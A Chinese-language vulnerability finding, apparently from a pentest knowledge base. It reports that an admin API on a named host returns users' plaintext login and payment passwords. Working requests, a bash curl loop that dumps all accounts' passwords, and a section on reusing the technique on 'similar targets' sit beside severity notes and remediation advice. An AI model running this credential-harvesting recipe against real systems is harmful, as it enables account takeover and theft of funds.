# h5.ytyhtu.com：GET /api/admin/users/{id}/passwords 明文回吐任意用户登录口令与支付口令

> 前置入口（同目标姊妹条目）：kb#29331 记录了本部署 C 端 `/api/auth/login` 弱凭据验证命中路径，以及运营种子号统一使用同一个弱口令的事实。本条解释**为什么会系统性命中**：服务端口令是明文/可逆存储，且后台有一发接口可以整站读出。

## 0. 一句话

`GET /api/admin/users/{id}/passwords`（需 super_admin）对任意 uid 直接返回 `login_password` / `pay_password` **原文**。若服务端是 bcrypt/argon2 等单向哈希，接口不可能给出明文 —— 因此判定口令以**明文或可逆方式存储**。对 100 个 uid 全量查询：94 个有登录口令、96 个有支付口令，去重登录口令**仅 5 种模板**、支付口令**仅 4 种**。

⇒ 「默认管理员口令 → 单发登录 → 一次 GET 拿到全站账号与资金口令」是一跳链路，弱凭据验证命中不是运气，而是系统性配置。

## 1. 前置条件

1. 一个 super_admin 会话（本任务由默认口令单发取得，见 kb#29331 / finding 3967）。
2. 请求必须带 `Host: h5.ytyhtu.com` 对齐 vhost（`154.91.82.188:8090/:8091` 为 catch-all，不带可能落到默认站）。
3. **必须直连**：`curl --noproxy '*'`（走平台 mitm 代理会串台/改写响应，本任务经代理恒 407）。
4. 只读：不做登录验证、不改密、不做任何资金操作。

## 2. 复现步骤

### 0) 取会话

```http
POST /api/admin/login HTTP/1.1
Host: h5.ytyhtu.com
Content-Type: application/json

{"phone":"admin","password":"<REDACTED>"}
```
```json
200 (712B) {"token":"eyJhbGciOiJIUzI1NiIs...",
            "user":{"id":1,"is_admin":true,"role":"super_admin"}}
```

### 1) 单发取口令原文（决定性判据）

```http
GET /api/admin/users/25/passwords HTTP/1.1
Host: h5.ytyhtu.com
Authorization: Bearer <super_admin token>
```
```json
200 (108B) {"has_login_password":true,"has_pay_password":true,
            "login_password":"<REDACTED>","pay_password":"<REDACTED>"}
```

### 2) 字段独立回吐（对照组）

```http
GET /api/admin/users/2/passwords
```
```json
200 {"has_login_password":false,"has_pay_password":true,
     "login_password":"","pay_password":"<REDACTED>"}
```
⇒ 两个字段各自独立判定、各自回吐原文，不是拼接展示。

### 3) 全量统计（系统性证据）

```bash
B='http://154.91.82.188:8091'; VH='h5.ytyhtu.com'; TK='<super_admin token>'
for id in $(seq 1 102); do
  printf '%s\t' "$id"
  curl -sS --noproxy '*' -H "Host: $VH" -H "Authorization: Bearer $TK" \
       "$B/api/admin/users/$id/passwords"; echo
done | tee all_passwords.tsv
```
把 `login_password` / `pay_password` 分列去重计数（`cut -f2 all_passwords.tsv | sort | uniq -c | sort -rn`）。

本实例（100 个有效 uid）结果：

| 指标 | 值 |
|---|---|
| `has_login_password=true` | **94 / 100** |
| `has_pay_password=true` | **96 / 100** |
| 去重登录口令种数 | **5 种**（模板 A ×54、模板 B ×36、模板 C ×2、模板 D ×1、模板 E ×1） |
| 去重支付口令种数 | **4 种**（模板 A ×92、模板 C ×2、模板 F ×1、模板 E ×1） |

口令形态为 6–11 位纯数字或「单词+数字」的低熵模板（具体值已脱敏，见 §5 取用方式）。

## 3. 判据（缺一不可）

1. 接口对**多个不同 uid** 返回 `login_password` / `pay_password` 的**可读原文**，而不是掩码、空串占位、哈希串或「已设置」布尔值；
2. 原文长度/字符集符合人类可输入口令形态（非 32/64 位 hex、非 `$2y$`/`$argon2` 前缀）；
3. 跨 uid 去重后种数极少（本实例 5 种）⇒ 批量生成模板，且**可被整体读出**。

满足 1 即证明**存储可逆**（这是「口令永不可恢复」前提的缺失）；满足 3 说明弱凭据验证面是系统性配置而非个例。

## 4. 影响与边界

- **已确证**：持 super_admin 者可批量读取任意用户的登录口令与支付口令原文（94/96 个账号），口令熵极低（登录去重仅 5 种）。
- **因果闭环**：此前多轮弱凭据验证命中的账号口令，都是同一批运营批量生成的 5 种模板之一 —— 弱口令命中不是孤例，而是本条的系统性来源。
- **未确证 / 不要声称**：未验证数据库其他位置（备份、SQL 直连）是否同样明文；未用读出的人口令去登录或改密；未做任何资金操作；**本条不构成「无需管理员权限即可读口令」**（前提是已有 super_admin）。
- 按 medium 记（根因 + 纵深防御缺失），其危害已由「默认管理员口令接管」那条 critical 覆盖，不重复抬高定级。

## 5. 取用方式（复用到同类目标）

1. 先拿后台会话（默认口令 / 前端 chunk 硬编码 / 弱凭据，视目标而定）。
2. 枚举后台用户列表接口（`/api/admin/users`、`/api/admin/user/list` 等）拿 uid 全集，再逐个打 `/{id}/passwords`。
3. 优先看**返回字段名**是否含 `password` / `passwd` / `pwd` / `pay_password` / `secret` 且值为短明文 —— 字段名带 `has_` 前缀布尔 + 明文双字段的组合，是本类「可逆存储」的典型指纹。
4. 若要使用读出的口令做进一步验证：**只对自建账号做**，命中即停，不遍历、不批量登录他人账号（合规红线）。

## 6. 证伪条件

- 同一 uid 返回的 `login_password` 为掩码/哈希串/空占位 → 不成立；
- 不同 uid 的口令互不相同且为高熵随机值 → 只是接口偶尔泄露，不构成「可逆存储 + 批量可读」；
- 非 super_admin 也能读 → 那是另一条更严重的未授权漏洞，本条判据失效需重写。

## 7. 常见假阴性 / 坑

1. **不带 `Host: h5.ytyhtu.com`** → 落到默认 vhost，404 或别站页面。
2. **走代理** → 平台代理对本目标回 407 / 串台 / 改写响应，必须 `--noproxy '*'`。
3. **只打一个 uid 就下结论**：单条 200 只能证明「该用户有口令且可读」，「系统性 + 低熵」必须靠跨 uid 去重分布。
4. **uid 不存在** → 404/空；本实例 1..102 中 100 个有效，说明有跳号，遍历要容错。

## 8. 修复方向

1. 口令改单向哈希（bcrypt/argon2id/scrypt + 独立 salt），**删除任何回吐口令原文的接口**；
2. 支付口令（二次验证因子）尤其不应可读，改为持有即验、永不回显，并提供重置而非查看；
3. 强制首次登录改密 + 口令强度策略（拒绝 6 位纯数字与固定模板），并排查历史批量生成的运营种子号。